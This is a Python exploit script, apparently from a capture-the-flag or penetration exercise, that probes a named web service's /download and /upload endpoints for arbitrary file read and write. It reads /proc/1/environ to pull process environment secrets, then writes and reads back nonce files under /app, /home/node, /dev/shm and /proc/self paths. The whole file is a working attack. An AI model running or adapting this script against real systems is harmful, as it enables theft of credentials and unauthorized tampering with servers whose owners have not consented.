#!/usr/bin/env python3
import base64
import json
import os
import subprocess
import time

BASE = "https://c2-www-web-where.whale-tw.com"
OUT = os.path.join(os.path.dirname(__file__), "write_surface_probe.json")


def curl(method, endpoint, body=None, timeout=8):
    cmd = [
        "curl",
        "-skS",
        "--http1.1",
        "-m",
        str(timeout),
        "-D",
        "-",
        "-o",
        "-",
        "-w",
        "\nCURL_HTTP_CODE:%{http_code}\n",
    ]
    if method == "POST":
        cmd += ["-X", "POST", "-H", "Content-Type: application/json", "--data-binary", body]
    cmd.append(BASE + endpoint)
    p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    raw = p.stdout
    marker = b"\nCURL_HTTP_CODE:"
    status = None
    if marker in raw:
        prefix, suffix = raw.rsplit(marker, 1)
        try:
            status = int(suffix.strip().splitlines()[0])
        except Exception:
            status = None
        raw = prefix
    sep = raw.find(b"\r\n\r\n")
    if sep >= 0:
        headers = raw[:sep].decode("latin1", "replace")
        data = raw[sep + 4 :]
    else:
        headers = ""
        data = raw
    return {
        "returncode": p.returncode,
        "status": status,
        "headers_tail": headers[-1000:],
        "body_b64": base64.b64encode(data).decode(),
        "body_text": data[:4096].decode("utf-8", "replace"),
        "stderr": p.stderr.decode("utf-8", "replace"),
    }


def download(name, timeout=8):
    return curl("POST", "/download", json.dumps({"filename": name}), timeout=timeout)


def upload(name, data, timeout=8):
    return curl(
        "POST",
        "/upload",
        json.dumps({"filename": name, "b64data": base64.b64encode(data).decode()}),
        timeout=timeout,
    )


def main():
    nonce = f"codex06-{int(time.time())}"
    payload = (nonce + "\n").encode()
    paths = [
        f"/proc/1/environ",
        f"/app/.{nonce}",
        f"/app/files/.{nonce}",
        f"/proc/self/cwd/.{nonce}",
        f"/proc/self/cwd/files/.{nonce}",
        f"/home/node/.{nonce}",
        f"/dev/shm/.{nonce}",
        f"/proc/self/fd/1",
        f"/proc/self/fd/2",
    ]
    result = {
        "base": BASE,
        "nonce": nonce,
        "health": curl("GET", "/download"),
        "proc1_environ": download("/proc/1/environ", timeout=6),
        "tests": [],
    }
    for path in paths[1:]:
        item = {"path": path}
        item["before"] = download(path, timeout=4)
        item["upload"] = upload(path, payload, timeout=6)
        item["after"] = download(path, timeout=4)
        item["roundtrip"] = nonce in item["after"].get("body_text", "")
        result["tests"].append(item)
    with open(OUT, "w") as f:
        json.dump(result, f, indent=2)
    print(json.dumps({"out": OUT, "nonce": nonce, "health": result["health"]["status"]}, indent=2))


if __name__ == "__main__":
    main()
